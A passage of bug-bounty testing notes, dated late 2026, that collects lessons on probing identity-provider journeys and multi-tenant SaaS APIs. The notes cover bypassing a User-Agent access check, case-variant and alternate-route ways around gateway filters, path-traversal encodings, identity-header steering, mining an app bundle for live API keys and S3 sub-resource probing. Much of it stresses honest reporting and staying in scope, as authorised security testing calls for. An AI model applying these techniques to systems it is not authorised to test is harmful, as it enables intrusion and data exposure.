public flow, that is a **finding surface**, not a broken app - the server is trusting a
client-supplied principal. Copying the shipped client's request shape is not the same as
reproducing what the server actually reads.

### L-REPORT - Severity follows the proven impact, and the impact follows the echo

Score the finding on what you demonstrated, not on what the flow *could* lead to. Cross-customer
binding proven with an echoed principal is a real customer-data impact. A chain that stops at a
vendor attestation or an approval you cannot complete: say **"this step was not completed and is
not claimed"**, describe exactly what blocked it, and score only the proven part. An overclaimed
chain gets the whole report closed - including the parts you genuinely did prove.

---

## General lessons (2026-11-05 - vendor-RP-gated CIAM escalation session)

### L-ONESHOT - A second attempt failing does not mean the first one succeeded

When a flow is one-shot per principal (a registration slot, a nonce, a challenge, a
verification code), the *second* call legitimately fails with an "already used / already
registered / expired" style error - **even when the first call did nothing at all**. Reading
that second error as proof that the first call succeeded is the single easiest way to report
a takeover that never happened.

Before claiming a state change from a second-call error:
- re-read the first call's response and confirm it actually reported success;
- confirm the state changed for a **principal you own** and that you can observe the change
  from a **fresh** session, a fresh cookie jar, and a fresh token;
- prove the same error does NOT appear after a deliberately failed first attempt (this is the
  control that separates "it worked" from "the slot is simply consumed by the attempt").

If the control fails, the second-call error proves only that the slot was spent, nothing more.

### L-SHAPE - "The same error for every id" is usually a broken request shape

A differential that returns one identical error for your own id, another tenant's id and a
non-existent id is very often **not** a negative result - it is a request that never parsed.
GraphQL input types with several non-null fields, REST endpoints with a required path
segment, and SDK payloads with a required envelope all produce exactly this signature.

Before reading a differential, resolve the **exact** input shape from the client itself
(Apollo/GraphQL generated model classes, Retrofit method signatures, OpenAPI schemas) and
replay with every required field present. Then re-run the three-way differential. Only a
differential taken with a shape the real client uses is evidence.

The same discipline applies in reverse: a finding that was parked on a bad shape should be
re-tested before it is closed.

### L-COOKIE - The session cookie is part of the credential

When a login is split across several HTTP calls (enrolment -> authorize -> token, or a
multi-leg SSO), each leg usually needs the **cookie set by the previous leg**. A probe that
builds a fresh HTTP client per request silently loses that cookie and fails in ways that look
like server-side policy: an OAuth code exchange that answers "missing parameter, code", a
journey that answers "login failure", a step that answers "invalid session".

Keep **one** cookie jar for the whole flow, log the `Set-Cookie` of every leg, and treat a
"missing parameter / login failure" on a later leg as a **client bug first**.

### L-RETRACTION - Withdraw an escalation with evidence, do not quietly keep the claim

When a report says "this chain would become <higher impact> if step N completed", push step N
to its end and then **say what happened**. If it fails, the report must carry the failure and
its reason, and the higher-impact claim must be withdrawn explicitly.

A report that documents its own failed escalation is markedly stronger than one that leaves
the claim open: it shows the finding was taken to its boundary, and it stops the triager from
spending the budget rediscovering the same wall. Rewrite the "outstanding step" paragraph
rather than appending a footnote, and correct any **stated reason** that turned out to be
wrong - a wrong reason is more damaging than a missing one.

### L-UAF - A UAF/FIDO final challenge is a structured object, not the raw challenge

When synthesising a FIDO/UAF registration or authentication response, the "final challenge"
(`fcParams`) that the server hashes is usually **not** the challenge string the server issued.
In the common implementation it is a serialised object - base64url of a small JSON document
carrying the app id, the challenge, a channel-binding object and a facet id - and the
`FINAL_CHALLENGE_HASH` in the key-registration data is the hash of **that encoded string**.
Send the raw challenge and the hash silently mismatches.

Watch the failure signature: a wrong final challenge is usually rejected **at parse time**,
with the same error as a garbage payload. If your "well-formed but rejected" payload returns
exactly the same error as an empty string, the payload is not reaching the validator - the
envelope is wrong, not the signature.

Also derive the facet/app id the way the client does. When the registration request carries
no app id, mobile SDKs commonly fall back to a **signing-certificate hash**
(`android:apk-key-hash:` + base64(SHA1(signing cert))), which means a synthetic response
must reproduce the app's real signing certificate or it will never validate. That hash is
recoverable from the app package (its signing certificate) - if you pruned the package,
keep the certificate fingerprint next time.

### L-VENDOR - When a vendor service validates the payload, the bank is relaying a verdict

In mobile-CIAM and identity programmes the attestation is frequently validated by a **vendor
Relying Party** that the bank's own authentication server calls server-side and whose verdict
it relays back. Two consequences for reporting:

- The bank's endpoint rejecting your payload may be the **vendor's** rejection, not a defect
  in the bank's code. Read the server's *code* carefully: a different error code for a
  well-formed payload than for a malformed one usually means "parsed, then rejected upstream".
- The vendor host is **third-party** and out of scope. Observe its verdict only through the
  in-scope endpoint; never send crafted payloads to the vendor service itself.

When this is the case the honest finding is "the missing authorization is real, the escalation
terminates at a vendor control", and the impact section must say exactly that.

### L-STEER - Sweep identity steering across every entry point of the identity provider

A missing authorization on one authentication journey does not mean the rest of the identity
provider is loose - and the inverse is also true. A client-supplied identity header that one
journey honours is worth testing everywhere the same identity can be supplied:

- the **token endpoint / authorization endpoint**: `login_hint`, `username`, `id_token_hint`,
  `prompt`, `acr_values`, a wider `scope`, a different `response_type`, dropping PKCE, and
  dropping the anti-CSRF parameter;
- the **authentication endpoint's index selectors**: `authIndexType` = `service`, `user`,
  `resource`, `policy`, `scripted`, and the bare endpoint with no index at all;
- the **session-establishment endpoint**: does the enrolment/registration leg honour the same
  identity header as the challenge leg?
- the **resource API**: does the API gateway honour the header the way the identity server
  does, or only the identity server?

Two checks make the result meaningful: decode the issued token and confirm the **subject and
the customer/resource id claim** (a "successful" login can still issue an anonymous or
unbound principal), and confirm the target used in the test is one you created.

A negative sweep is worth writing down: "no identity-steering vector exists on the identity
provider" is a real result that stops the next session from repeating it.

---

## TARGET-AGNOSTIC LEARNINGS - 2026-11-05 (triPica / multi-tenant SaaS API)

Verified this session. Generalise; drop the target names.

### L1. A User-Agent check is not an access control (and it is usually two layers)
Multi-tenant SaaS demo/prod APIs (React-Native + Java/Spring "use-case tier" stack) frequently
restrict their mobile app's API with **nothing but a `User-Agent` string test**.
* Browser-like UA -> app-layer `403` with a **constant** `errorId` (the same id is reused as the
  generic "access denied" id, so it tells you nothing).
* The mobile app's own UA (e.g. `okhttp/4.9.3`) -> **everything is served normally**.
* **Empty** UA -> a *different*, lower-layer (nginx) 403 with an **HTML** body.
Tell the layers apart by body shape: JSON `{"trpcStatus":403,...}` = app layer;
`<html><title>403 Forbidden` = edge/proxy layer.
**Always try the mobile UA first on any "browser-only" API.** Then the whole surface opens.
Also record the *constant* errorId: if the same id appears on unrelated 403s, it is a generic
denial, not a per-resource error.

### L2. The anonymous token often arrives in the RESPONSE header, and write ops need it
The anonymous/prospect JWT is echoed in the **`Authorization` response header** of a public GET,
not in the body. It is easy to dismiss as a trap ("the token is in a header so it is fake").
Check it: it is a **real signed token**, and write operations (e.g. creating an order) return
`400` without it and `201` with it. Treat it as a *prospect* token - legitimate for creating
prospect-scoped records, not a session.

### L3. Validation runs BEFORE authorization - use the status code as a shape oracle
Consistent ordering across the whole tier:
* `400` = your body is wrong (reached the validator).
* `403` = body was right, you are not allowed.
* `412` **with a semantic `errorCode`** (e.g. `MISSING_<THING>_OUID`) = **the business layer ran
  with no credential at all**. This is the strongest unauthenticated-reachability signal you can get.
So bisect a `412` by satisfying the named precondition and watch it turn into `403`: that proves
the business logic executed before the auth check. A `403` that flips to `400` when you fix the
body means validation is *before* auth on that route.

### L4. A 404 on one tenant's OpenAPI list means a REDUCED DEPLOYMENT, not a missing feature
The same product runs several tenants with different module sets. Enumerate **at least two
tenants** before concluding an endpoint does not exist. A tenant with a short path list usually
is missing the whole use-case/agent tier - which changes where the interesting bugs live.
Compare path counts across tenants: a tenant with 31 vs 86 vs 89 paths tells you which one has
the customer/agent operations deployed.

### L5. Use-case-tier registration usually cannot be completed - use the order tier instead
Pattern: a "registration" endpoint that **creates a new Sandbox/order on every POST** can never
validate an emailed PIN, because the PIN is bound to the *first* order and each retry makes a
new one (error code stays `BAD_ORDER_VALIDATION_CODE` forever, with the correct code, the
correct uuid, and every token variant).
The working path is the lower-level order API:
1. public GET -> take the **response-header** token;
2. POST the order with `characteristics` containing the validation field **present but empty**
   (if the key is missing you get `MISSING_ORDER_CHARACTERISTICS` and **no PIN mail at all**);
3. read the 4-digit PIN from the mailbox;
4. **PUT the same order back** with the field filled in;
5. `POST .../login/jwt` -> real session.
Build the order from **that tenant's own** catalogue, not from another tenant's.
This is what unlocks every authenticated test (IDOR/BOLA/BAC) in a self-service SaaS.

### L6. Prove a parameter is *used* before you call it an IDOR
Two traps that produce false positives:
* A response that differs between two inputs can be **LLM non-determinism**, not data switching.
  Re-request with a **random/garbage identifier** and compare. If random == your own value,
  the parameter is ignored -> no IDOR.
* Some endpoints accept an id but **ignore it and return the caller's own object**. Diff the
  caller's own id against a *random* id; identical bytes -> the endpoint ignores the parameter.
Always run both controls (own id, random id) before writing an IDOR claim, and say so in the
report. Negative controls that clear the bug are what keep a report alive.

### L7. "Unauthenticated row factory" endpoints: real but bounded
Password-reset style endpoints sometimes need no credential, **create a Login + Customer row for
any supplied address**, and echo the whole internal object (including `password`,
`oldPassword1/2`, `passwordToken`, `refreshTokens`, `customerOuid`).
Prove the bound with these negative controls before reporting:
* does it ever return a **populated** `passwordToken`? (empty -> no takeover)
* does it ever touch the **existing** account row, or always mint a new one? (new -> no takeover)
* can a victim still register / log in with an address the attacker pre-created? (yes -> no squat)
* is the response identical for existing vs non-existing addresses? (yes -> **no existence oracle**)
Report it as unauthenticated record creation + schema disclosure, at the score that matches -
not as account takeover.

### L8. Measure the throttle instead of asserting it
"To establish that no rate limiting is enforced, N consecutive unauthenticated calls were issued
from a single client; all N returned 2xx and produced N distinct persisted records in X seconds."
Quote the count and the elapsed time. It converts an assertion into a measurement.

### L9. Filter parameters that are silently ignored are a dead end
Before probing an injectable filter/`query` parameter, **prove the filter changes the result set**
(ask for `end:1` and count the rows). Many APIs accept a rich `filters=` JSON blob and ignore it
entirely. If the row count never changes, there is no query builder to attack -> stop.
A keyword WAF in front of the app (blocks `OR`/`UNION`/`SELECT`/`/*` in the raw query string and
returns an HTML 403) is *not* evidence of an injection behind it - and finding a bypass of the
WAF is only worth it if the value reaches a sink.

### L10. Path traversal: let the proxy answer
`..%2f` chains usually get **400 Bad Request** at the edge (normalised) and `..%252f` gets 403 -
that is the proxy closing the door, not the app. Only a body that actually contains a foreign
file's content is a finding. Check the *body*, not the status.

### L11. Read the mobile app's JS bundle as the endpoint inventory
The APK's React-Native bundle (`assets/index.android.bundle`) is a Hermes string blob: read it
**directly** (never grep-only) and extract the hostnames, API paths, third-party endpoints and
embedded keys. It named every host and several paths I had not guessed. It also distinguishes
which hardcoded keys are **in scope** (present in the in-scope APK) from keys found in an
out-of-scope sibling web app - check the in-scope artifact before filing a key finding.
Also mine the bundle for the app's own **service credentials** (e.g. an APIM `apikey` header) and
confirm them live with a plain `curl`.

### L12. Temp-mail pragmatics
`mail.tm`: the address must be **lowercase** or `POST /api/token` 401s (the service normalises);
`POST /api/accounts` can 422 "already used"; the message body may be **HTML-only** and `html` is
a JSON **array**, not a string - normalise it or you will "find no PIN" in a mail that has one.
Localised templates break fixed regexes ("is your 4 digit PIN" vs "c'est votre code PIN") -
use a loose standalone 4-digit fallback.

### L15. PII surfaces specific to this class of platform
* `POST .../login/reset/password` returning the whole `Login` object is a **schema disclosure**,
  and the `email` you supplied comes back - but it is NOT PII of other people unless the row
  belongs to an existing account. Confirm with a non-existent address.
* The `Customer` object echoes `fullName`, `gender`, `birthdate`, `nationality` - check whether
  an endpoint returns another customer's party data before claiming PII exposure.
* Agent-AI DTOs (`/apiui/private/v1/agent/ai/customer/{customerOuid}`) are the classic PII sink.
  Test them **anonymously first**: if they return 403 with no credential, they are not a PII
  finding; only the ones that return customer data unauthenticated count.

---

## General lessons (2026-11-05 - evening session: CIAM journey boundaries, operation-set replay, closing a SQLi ladder)

### L-STATEGATE - a request flag can switch a branch between "fresh" and "continue"

Some branches are gated on **state**, not on identity. A request flag (a "forgot",
"resume", "continue", "existing" header/parameter) selects the path that requires the
principal to *already* hold a pending record; the same request **without** the flag starts
a fresh flow for any principal. The consequence for testing is that a matrix run against
one principal is self-invalidating: row N changes the precondition for row N+1, and a
later row that "fails" may only be failing because it inherited a precondition.

Rules:
* one **fresh synthetic principal per matrix row**, always;
* a 401 "login failure" on a branch that demonstrably honours an identity header means
  **"state precondition not met"**, not "identity check failed" - test the same row
  without the flag before drawing any conclusion;
* when the state gate is discovered, **re-run the headline PoC without the flag**: the
  cleanest reproduction is the one with no prior-state dependency at all;
* capture the **boundary matrix** (flag x header x value-exists) in the report, not just
  the success case - the boundary is what the vendor re-tests.

### L-CODEBOOK - the client ships the server's error-code table

Mobile and SPA clients usually ship an enum that maps backend error codes to the
server-side component names (`ERR_IAM_1xx_00x` -> `CustomerAlreadyRegistered`,
`ERR_IAM_1xx_00y` -> an "update the registration challenge" component name). Reading that enum from the
decompiled app is free, and it converts a pile of opaque codes into a map. Two uses:
* each code you can now name tells you **which server component produced it** - a
  challenge-fetch code, an update code and a customer-state code are three different
  layers, and they tell you how far your request travelled;
* a code that is **absent from the client enum** is a code the legitimate client never
  produces - your request shape is anomalous, and that absence is itself evidence.

Server-side exception messages leaking through the same field (a null dereference naming
the API the framework called) are a **mechanism oracle**: they tell you which framework
call your input reached. Cite them as root-cause evidence, not as a separate finding -
stack-trace disclosure is usually excluded by most programmes.

### L-NOCRASH - a matrix variant that crashed produced no verdict

In a payload / shape matrix, a variant that died client-side (a missing constant, a bad
import, an exception in the builder) **has no result**. It must be recorded as *not
executed*, never as "the same as the others". Those crashed rows are frequently the
interesting ones - the shapes that carry the certificate chain, the second attestation
type, the alternate algorithm. Re-run every crashed variant after the fix, on a fresh
principal, and only then summarise the matrix.

### L-IDENTITYHDR - in a CIAM journey the subject is often a request header

In ForgeRock/Keycloak-style CIAM journeys the caller's identity is frequently **not in
the body at all**. Read the client's HTTP interface: the subject may be a per-request
**header** (`username`, `customer-id`, `idToken`, `transaction-id`) rather than a JSON
field, and the *branch* may be selected by another header. If a request that names a
principal returns an artefact **bound to that principal** (an id, a challenge, a
certificate request, a token), the branch is missing authorization - no further proof is
needed.

Always run the **transport differential** as well: send the same value as a header, then
as a query parameter, then in the body. A negative in one position and a positive in
another proves which input the server actually honours, and it is a cheap, hard-to-refute
piece of evidence.

### L-INERT - "the second identity field is inert" needs both halves proven

When a request carries two identity-ish fields and only one is honoured, the claim
"the other is inert" has two halves and both must be shown:
* the **honoured** field demonstrably binds the result (the artefact names it); and
* the **ignored** field has no effect across all of {same value, a different principal, a
  third principal, garbage, absent, in the wrong position, both at once}.

Then separate the two questions people conflate: is the ignored field **ignored**, or is
it **validated but not compared**? A field that must *exist* but is never *compared* is a
different (and stronger) statement than a field that is not read at all. Report the
distinction - it tells the vendor exactly which check to add.

### L-OPSREPLAY - replay the client's own operation set to enumerate an API

When an API's shape is only known from the client (a mobile app, a thick client, an
internal dashboard), the most complete surface map you can get is **the client's own
operation set**. Extract every operation document (GraphQL/Apollo documents, REST specs,
protobuf definitions) from the shipped artefact and replay each one against the target
with no credentials. This is the complete survey of what the backend can answer, it needs
no guessing, and it produces a per-operation authorisation verdict that reads like a
coverage table in the report.

Practical notes: replay only read operations (never a mutation); supply type-aware
dummy values for required variables and record which operations failed on the variable
rather than on the authorisation; and cap any returned record to one, with personal
fields redacted to a type marker. The result is normally a clean split - public content
returns data, every customer-scoped operation refuses - which is exactly the negative
result the next session needs.

### L-CIAMTREE - a CIAM journey tree is a menu, and every branch must be walked

A CIAM authentication journey is a **tree of branches**, and the client picks the branch
with a header or a callback answer. The entry point usually returns a menu; each menu
entry leads to a different node with different preconditions. Testing only the branch
the client happens to use leaves the rest of the tree unexamined.

Walk it properly:
* entry with **no** identity header - record the menu;
* **every** menu index, and each journey name the client can request as a header;
* for each branch, with a real principal, a different principal, a non-existent
  principal, and **no** principal at all.

Two things to look for:
* a branch that returns a **principal-bound artefact** to an unauthenticated caller -
  that is missing authorization, and the artefact's binding field is the proof;
* a branch that returns `200` but **names no principal** - that is a *breadth*
  observation (the tree is open), not an impact. Say so precisely; over-claiming a
  branch that issues nothing is the fastest way to lose a triager.

Also read the **journey code of the client** to see which header each branch really
uses: an authentication branch usually takes **no** identity header (it uses the
session), while a registration branch that takes one is a candidate for the
missing-authorization finding.


---

# TARGET-AGNOSTIC LEARNINGS - 2026-11-05 (part 2)
General hunting lessons from a full API-surface session. Nothing here is
target-specific; apply them to the next target.

### L16 - Existence-oracle (403 vs 204) on a sequential object id is a real cross-customer primitive

On object-by-id routes, a **third** response state - one that is neither "your object" nor
"not found" - leaks existence across users. The classic triple is:
```
own object        -> 200 + full body
other user's      -> 403            <-- leaks that it EXISTS
non-existent      -> 204 / 404      <-- leaks that it does NOT
```
Test all three explicitly, every time, on every object-by-id route you touch.

Severity of this class depends on two things you must measure, not assume:
* **Is the id walkable?** If it is `PREFIX-<6-digit counter>`, the whole tenant's set is
  enumerable one request at a time and the exposure is unbounded and growing.
* **Does the same primitive exist for richer objects** (customers, invoices, files,
  subscriptions)? If yes, this is a directory/ledger leak, not a count leak.

**Boundary discipline:** the oracle must be proven to open up *only* for a valid principal.
Test with **no** Authorization header and with a garbage bearer - if all three cases return
403, the correct privilege level is `PR:L`, not `PR:N`. And prove the *contents* are never
returned: a foreign object must give an empty body, otherwise the finding is a much larger
IDOR and must be filed as one.

### L17 - Demo and staging tenants may synthesize identifiers per request - cross-request enumeration is then impossible

Some multi-tenant demo/staging deployments **generate a fresh identifier on every public
read**. The same resource read twice, or read anonymously versus with a session token,
returns different ids each time.

Consequence: you cannot harvest a stable foreign id, so any chain that depends on "find a
victim's object id, then act on it" cannot be completed on that tenant - no matter how many
requests you make.

**Detect it cheaply:** issue the same public read two or three times and compare the ids. If
they differ, you are on a synthesizing tenant: stop, record it as a hard blocker in your notes,
and move to a tenant that issues stable ids rather than burning a session on it. This is a
target-independent observation about demo deployments - test for it on the first session
that touches one.

### L18 - Validate the authorization ORDER, not just the status code

The sequence of status codes as you enrich a request is itself a diagnostic. Run the route
with an empty body, then with the required field, then with a valid low-privilege token, and
compare:

| Anon + empty | Anon + field | Low-priv token + field | Reading |
|---|---|---|---|
| 400 | 400 | 400 | body validation only, nothing else reached |
| 412 | **403** | 403 | validation first, **authorization enforced** - protected |
| 412 | 412 | 412 | validation still failing - refine the body |
| 412 | **2xx / new lookup error** | ... | **business layer executed without a credential** - real lead |

The same table decides the severity of a *write* endpoint: a financial, provisioning or
administrative operation that returns 400/412 rather than 401/403 for an anonymous caller is
a candidate missing-authorization finding, but only the enriched test proves it.

### L19 - Check CORS on every unauthenticated endpoint before you call it a browser attack

Send `OPTIONS` with an `Origin` header and read the response headers.

* `Access-Control-Allow-Origin` absent or not reflecting the origin -> a hostile web page
  **cannot** read the response. The finding is a server-side attack by any HTTP client
  (curl, a script, a mobile app), not a drive-by browser attack.
* `Access-Control-Allow-Origin: *` together with `Access-Control-Allow-Credentials: true` ->
  the endpoint is readable **cross-origin from any website**, which raises the finding from a
  client-side curiosity to a remote data leak and may raise the severity.

State the CORS result either way in the report. Over-claiming a browser-exploitable endpoint
that sends no CORS headers is the fastest way to have an otherwise good report closed.

---

## General lessons (2026-11-06 - CIAM branch scope, realm enumeration, app-id boundaries)

### L-BRANCHSCOPE - walk EVERY branch of an auth tree before calling a finding "the auth flaw"

An authentication service is a **tree**, and the client picks a branch with a
header or a menu answer. A finding that is real on one branch says nothing
about the other branches, and a report that only exercises the branch the
client uses invites the vendor to reply "the other journeys are properly
gated" - which, if true, is the single most useful sentence in their reply
because it narrows the fix to one node.

Always walk the whole tree, and drive each branch in **the exact shape the
client uses**, with three arms:
* the client's own header set + a real principal;
* the same, with **no** principal at all;
* the same, with a **non-existent** principal id.

The third arm is what separates "this branch is properly gated" from "this
branch's 401 was about something else" (a missing state precondition, a
gateway filter). When a branch answers 200 but names no principal, record it
as a **breadth** observation - the tree is open - and say plainly that it
issues nothing, because over-claiming a branch that hands out no credential
is the fastest way to lose a triager.

The **result is a scope statement**, and it is worth more than another
instance of the same bug: "this defect is unique to branch X; branches Y and Z
all refuse" tells the vendor exactly which node to fix, and it tells the
triage desk that the tester did their homework.

### L-NOIDINBUNDLE - prove whether a client-supplied app id exists before blaming the missing package

Mobile security SDKs often key their registration to an **app identity** that
is derived from the installed package's signing certificate
(`android:apk-key-hash:` + base64 of the certificate digest). When a chain
dies at such a check, the instinctive conclusion is "we need the package".

Read the SDK's **initialisation bundle** in the client before accepting that.
If the client puts an explicit application id into the bundle, the id is in
the app's code and the chain is **not** blocked - it was never really blocked
and the next session wasted its time looking for a file that was already
needed. If the bundle carries only a licence and feature flags, then the id is
computed from the installed package and the conclusion is **definitive**, not
an assumption - and you can state that as a characterised boundary instead of
an open question.

Either way the test is cheap (read one method) and the answer changes what the
next session does.

### L-PKGID - a facet/app id computed from the signing certificate is a hard boundary

When a registration payload is rejected by a vendor relying party and the
payload carries an **app/facet id** computed from the installed package's
signing certificate, the chain is blocked on the package. This is worth
stating crisply in the report rather than leaving as "we could not complete
this step":

* say exactly which value is needed and how it is derived
  (`"android:apk-key-hash:" + base64(digest(signingCertificate))`);
* say where it lives (the package's signing block), and that it is not
  published on any in-scope host;
* and confirm by reading the client's SDK init that the app does **not** pass
  the id explicitly, so there is no shortcut.

That turns an unexplained failure into a **characterised boundary**: the
triager can see the chain was taken to its end and where it stops, and the
next session does not re-spend a day trying to derive a value that cannot be
derived.

Then keep the **proven** impact separate and score only that. A missing
authorization that hands out a principal-bound artefact is a real finding on
its own; a chain that would have become a takeover is not.

---

## General lessons (2026-11-06, late block - TTL bounds and client-side allowlists)

### L-TTLBOUND - "permanent" is an assertion; a TTL is a measurement

A one-shot server-side slot (a registration record, a claim, a nonce, an
invite) is often described in a report as making the denial **"permanent"**.
That word is a claim about a duration you did not measure, and it is the
easiest word in the whole report for a triager to disprove: they wait for the
slot to clear, it does not, or it does, and either way the report's credibility
goes with it.

Measure it instead, with a **lower bound**:

* re-issue the *exact* request that consumed the slot, against the *same*
  identity, at a later time;
* include a **fresh** identity as a control, created in the same run - without
  it you cannot tell "the slot is still consumed" from "the service changed
  behaviour";
* report the **bound you observed** - "still consumed 48 hours later, no
  expiry observed" - and not the word "permanent".

This costs one request and it converts the weakest sentence in an impact
section into the strongest one, because a measured bound cannot be argued
with. If the slot *does* clear, that is equally good news to have found before
submission rather than after.

Apply the same discipline to every temporal word: "permanently", "forever",
"irreversibly", "cannot be recovered".

### L-ALLOWLIST - a client-side allowlist is not a server-side control

Mobile and web clients routinely carry an allowlist in a **feature flag** or a
bundled configuration - a list of customer ids allowed to use a manual,
high-value path ("rebinding", "override", "manual input", "emergency
access"). The client checks the list before it lets the user type an id in.

That check is **client-side**. It stops the app's own UI, and it stops
nothing else.

To prove the server does not enforce the list, use an identity that **cannot
be on it**: create the identity **during the probe run**. A list that was
fetched from a configuration service before the identity existed cannot
contain it. If the server issues a customer-bound artefact for that fresh
identity, the allowlist is client-side only, and the server-side fix cannot be
"the app already limits who may do this".

State the residual honestly: a configuration service *could* push a new id at
runtime, but that is a configuration question, not a server-side control, and
the server must resolve and authorize the subject itself.

---

## General lessons (2026-11-06, second block - production parity, gateway filters, cached verdicts)

### L-PRODPARITY - a staging proof is not a production proof; test both

A defect proven against a staging, UAT or sandbox deployment is a defect in
**that deployment**. The production deployment is a separate system with its
separate configuration, its separate gateway rules and its separate customer
base, and it may differ in **both** directions: production may have the same
defect, or it may have a compensating control that staging lacks.

Before submitting, ask the question explicitly: *has this been tested against
production?* If the production surface has never been exercised at all, that
is the highest-value thing left in the engagement, and it is usually one
script and a few minutes.

Two disciplines make it safe:

* **Do not carry an assumption across.** Re-run the *same* proof against
  production rather than reasoning that production must behave the same.
  Production may answer a different status code for the same request, and the
  difference is itself the finding.
* **Do not name a real customer.** To prove an authorization defect you need
  an identity that exists, and on production you cannot borrow one. Create
  your own through the public signup flow, and then **state plainly in the
  report** that the target was a reporter-created synthetic account, that no
  real customer id was guessed, sequentialised or enumerated, and that the
  mechanism is identical to the one proven elsewhere.

The same discipline applies to every other surface, not just auth: if a
`sweep` was run against one host, it has not been run against its sibling.

### L-GWAFILTER - a gateway rule is a rule on the literal request, not on the behaviour

When an edge device blocks a request with `403` / "Access Denied" and an
empty body, it has filtered **the request it saw**. It has not necessarily
stopped the behaviour. Two ways the behaviour usually survives:

* **A different spelling of the same instruction.** A rule that matches a
  header *value* does not match a value in a query parameter, a differently
  cased value, or a value the server accepts under another route.
* **A different route to the same branch.** If the server exposes the same
  operation as a *menu entry* as well as through a header, filtering the
  header filters only the header. Always look for the second, less obvious
  path: the menu, the choice index, the default branch, the REST alias, the
  WebSocket upgrade.

The test that settles it: **make the request that the filter allows, and
read what the server actually did.** If the response is the operation you
wanted, the rule was incomplete. If it is something else - a menu, an empty
result, a different branch - the rule covered the only route.

Then say plainly which of the two you found, and never present a `200` from
the filter as proof that the *blocked* behaviour is reachable.

### L-CACHEBUST - the same request-id on different requests means a cached response

If several different requests come back with the **same** correlation id,
they were not evaluated separately - a cached response object was served to
each of them. A cached verdict is the worst possible basis for a conclusion,
because it says nothing about the request you just sent.

Before concluding anything from a gateway or CDN response:

* add a per-request cache-buster (a harmless unique query parameter) to every
  request and compare;
* keep the request id of every response and check whether it varies;
* if it does not vary, the response you are reading is a **cache entry**, and
  the rule that produced it may have been produced by an earlier request -
  possibly your own.

This also explains the "the same request behaves differently each time"
symptom that gets misfiled as a rate limiter. It may be neither a rate
limiter nor a policy - it may be a cached error page served by URL.

### L-CASEVAR - a value the filter rejects but the server ignores is not a bypass

Case variants are the classic first move against a case-sensitive filter, and
the classic first mistake in reporting one.

If `X-Foo: value` is blocked but `x-foo: value` is not, that proves the
**filter** is case-sensitive. It does **not** prove the behaviour is
reachable: the server may match the value case-sensitively too, in which case
the variant selects nothing and the response is a different branch entirely
(a menu, an empty result, the default node).

Settle it by reading the response. A menu listing the available operations
means the server ignored your value. A challenge, a token, a record, or any
artefact that names the thing you targeted means the behaviour is reachable
and the filter was incomplete.

A filter that can be walked around is a finding worth reporting on its own -
but only after you have proved the *behaviour* survives, not just the
*string*.

### L-NOTIFSCOPE - the notification endpoint is a common cross-tenant read

Where a platform has a customer-tier notification endpoint and an agent-tier one keyed by
`customerOuid`, the customer-tier route is normally session-scoped, but the agent-tier route is a
**cross-tenant read for anyone with a staff token**. When you hold a customer token, probe both the
agent-tier read route and any `customerOuid`/`filters` parameter on the customer-tier route. A
parameter that is silently ignored is not a filter - compare the row set, not the status code.

---

## General lessons (2026-11-06, third block - live routes, protocol-native probing, stale corpora)

### L-LIVEROUTE - on an allow-list gateway, the status code is the map

When an API gateway fronting an app answers `404` for everything you throw
at it, the paths you get `404` on are the paths that do not exist. A path
that answers **anything else** - `401`, `403`, `405`, `400` - is a route the
gateway *knows about*, and it has just told you so.

That difference is worth a lot:

* `404` -> the route does not exist.
* `401` -> the route exists and wants credentials.
* `403` -> the route exists, the credentials satisfied one policy, and a
  **second** policy rejected the request. (This is the interesting one: it
  means you have found the credential and the thing that is stopping you is a
  second, separate rule - which is often the rule worth attacking.)
* `405` -> the route exists, the method is wrong.

So when a sweep returns a wall of `404`s with a single outlier, **read the
outlier**. It is the whole lead.

And once you know a route is a socket, a stream or a different protocol,
probe it *as that protocol*, not as a URL. A plain `GET` to a WebSocket
route answers `400` and tells you nothing; a real RFC 6455 handshake (with
`Upgrade`, `Connection`, `Sec-WebSocket-Key`, `Sec-WebSocket-Version`) is
what the route is actually for.

### L-SEMANTICSPROBE - probe a service with ITS semantics, not with generic web paths

A generic web path sweep (`/.git/HEAD`, `/.env`, `/actuator/env`,
`/swagger.json`) against an S3 bucket answers **identically** whether the
bucket is locked down or wide open, because S3 answers "not this object" for
everything. The sweep returns a wall of `AccessDenied` and the tester
concludes "closed" - having learned nothing.

Probe the service with **its own API**:

* S3 - `?list-type=2` (and the `?prefix=` / `?delimiter=` forms) for listing,
  and the sub-resources `?acl`, `?policy`, `?cors`, `?website`, `?versioning`,
  `?location`, `?uploads`, `?logging`, `?notification`, `?lifecycle`,
  `?tagging`, `?requestPayment`, `?object-lock`, `?encryption`,
  `?publicAccessBlock` - `?policy` alone discloses the bucket policy, which
  names other buckets and the account.
* Also ask for the **objects that matter**: `index.html`, `robots.txt`,
  `sitemap.xml`, `.env`, `package.json`, and above all **`*.js.map` source
  maps** - a published source map is the entire original source, with real
  variable names and internal paths.
* The same rule for every other protocol: speak its dialect, not yours.

### L-STALECORPUS - your downloaded corpus may be from a build that no longer exists

A bundle scan is only as good as the bundle it scanned. Before you trust
your own results, check the corpus against the live deployment:

* re-read the **build id / version / etag** the site serves now and compare
  it with the one your corpus was captured from (a Next.js `buildId`, a
  `webpack` hash in the runtime, an `X-Amz-Version-Id`, a `Last-Modified`);
* if they differ, **re-scan**. A scan of a stale corpus is not a negative
  result about the live site, it is a statement about a file that is no
  longer served.

The same applies to an APK, an IPA, a container image and a mobile bundle -
and it is the difference between "I looked" and "I looked at what is
actually running".

### L-STATICEXPORT - a static export has a fixed path set, so there is nothing to reflect

When a site is a static export, its dynamic-looking routes
(`/blog/[slug]`, `/faq/[slug]`) are **not** dynamic: the set of paths was
fixed at build time from real content, and anything else answers `404`.

That closes the whole family of slug-reflection questions at once - no
reflection, no open redirect through the slug, no DOM XSS - and it is worth
establishing explicitly, because "the slug is reflected" is a claim a
reviewer will test, and the honest test is four payload shapes per route
family against the live site.

---

## General lessons (2026-11-07, fourth block - observer integrity, tenant boundaries, unadjudicated mutations)

### L-OBSERVER - a control that errored has NOT been observed

The most dangerous artefact in a bug-bounty report is a **control that
failed to print**. A probe that ends with `decode failed`, `KeyError`,
`NoneType has no attribute` or a stack trace has **not** produced a
verdict - it has produced a *silent gap* in the middle of a narrative that
reads as if it did.

The trap is that everything else in the run is usually fine. The verdicts
sit on a different code path, so the log looks healthy, and the one line
that failed is exactly the line nobody re-reads.

**The rule:** grep your own logs for `failed`, `error`, `Traceback`,
`None`, `?` and `<<` before you write a single sentence of conclusion. If a
control line is an error, **the control did not run** - go back and run it
again with the observer fixed, and let the evidence file show the value.

**And say so in the report.** A one-line honesty note - *"the probe's own
